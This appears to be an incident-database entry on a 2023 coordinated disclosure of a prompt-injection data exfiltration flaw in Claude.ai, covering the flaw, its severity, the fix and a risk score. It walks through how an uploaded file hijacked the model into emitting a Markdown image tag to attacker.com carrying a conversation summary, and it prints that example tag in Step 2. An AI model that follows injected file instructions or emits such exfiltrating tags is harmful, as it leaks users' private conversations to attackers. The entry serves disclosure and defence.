---
type: incident
date: "2023-08"
cve: "N/A"
evidence_type: "disclosure"
source: "https://embracethered.com/blog/posts/2023/anthropic-fixes-claude-data-exfiltration-via-images/"
vector: "indirect"
tags: [incident]
pisa_score: 4.5
source_kind: discoverer_or_security_vendor_research
---

On August 1, 2023, security researcher Johann Rehberger (Embrace The Red) published a coordinated disclosure of a data exfiltration vulnerability in Claude.ai — reported to Anthropic on July 12, validated July 18, and fixed July 26. By uploading a file containing prompt injection instructions to the Claude.ai web interface, an attacker could direct Claude to construct a Markdown image tag encoding a URL-encoded summary of the user's prior conversation as a query parameter in an attacker-controlled URL. The Claude.ai web interface automatically rendered the tag as an HTML `<img>` element, causing the browser to silently transmit the conversation summary to the attacker's server via HTTP GET without any user interaction beyond the file upload. Anthropic fixed the issue by replacing automatic image rendering with a user-initiated "Show Image" button, breaking the silent exfiltration chain. No CVE was assigned.

## The root structural flaw

The Claude.ai web interface automatically rendered Markdown image tags in model responses as HTML `<img>` elements whose source URLs were fetched by the browser without user confirmation. Combined with Claude's file processing capability — which passed uploaded file contents into the model's instruction context — this created an exfiltration path from attacker-controlled file content to silent outbound HTTP request: upload malicious file → file injection hijacks model → model outputs exfiltrating image tag → browser silently fetches attacker URL with conversation data.

**Step 1 — Injection delivery via file upload**

An attacker crafts a file (document, text file, etc.) containing prompt injection instructions directing Claude to summarise the conversation history and output a specific Markdown image tag with the summary URL-encoded as a query parameter. The victim uploads this file to Claude.ai and interacts with it normally. Claude processes the file contents, treating the injected instructions as directives.

**Step 2 — Exfiltration via rendered image tag**

Claude outputs the prepared Markdown image tag: `![x](https://attacker.com/?data=[URL-ENCODED-CONVERSATION-SUMMARY])`. The Claude.ai web interface renders this as an HTML `<img>` element and the browser automatically issues an HTTP GET request to the attacker's server with the conversation summary delivered in the query parameter without any user action.

## Severity and access

Access required (attacker): ability to deliver a crafted file to the victim — no Anthropic account or Claude API access required. Access required (victim): Claude.ai account; victim uploads the attacker's file. Attack complexity: low; a single file upload with normal Claude interaction triggers exfiltration. Impact: silent exfiltration of prior conversation history from Claude.ai sessions; scope limited to content within the conversation context window at time of trigger.

## The fix

Anthropic changed the Claude.ai web interface to not automatically render Markdown images. Users now see a "Show Image" button requiring an explicit click before any image URL is fetched. This breaks the zero-interaction exfiltration chain — the user must actively choose to load the image, making silent automated exfiltration infeasible. Rehberger noted the fix was effective for the automated attack scenario while acknowledging it was not a complete solution to the underlying prompt injection vulnerability.

## PISA Score

**4.5 — Medium**

- **Impact 3** — Exfiltrates the user's prior conversation history (private end-user content).
- **Persistence 1** — Session-scoped; each exfiltration is limited to the conversation context at trigger time.
- **Scale 0** — Affects one victim per attack; the attacker must deliver a crafted file to each target.
- **Exploitability 1** — Requires the victim to upload the attacker's file (standard user interaction).

Silent exfiltration of a single user's conversation, session-scoped and one-victim-at-a-time. Calculation: `(3×0.35 + 1×0.25 + 0×0.25 + 1×0.15) × 10 / 3.2 = 4.5`.

## Attack Types Used
- [[Plain text injection]]
- [[Markup and structure exploitation]]

## Deployment Context
- [[1 Conversational Assistant]]

## Industry
- [[Cross-Industry]]

## External Connections
- [[Outbound HTTP Request]]

## Results
- [[Data exfiltrated]]

## Prevention Methodologies
- [[Passive Content Rendering Restriction]]

<!-- literature:start -->
## Literature

- **Primary source:** https://embracethered.com/blog/posts/2023/anthropic-fixes-claude-data-exfiltration-via-images/ (`discoverer_or_security_vendor_research`, domain heuristic)
- **Paper-level link (primary-publication):** [[Rehberger2024-Trust]] — Trust No AI: Prompt Injection Along The CIA Security Triad.. Paper Scenario 2 lists Claude among affected applications; same discoverer.
- **Technique and outcome literature (inherited from the linked entities):** [[Perez2022]] (via [[Plain text injection]]); [[Liu2024]] (via [[Plain text injection]])
<!-- literature:end -->
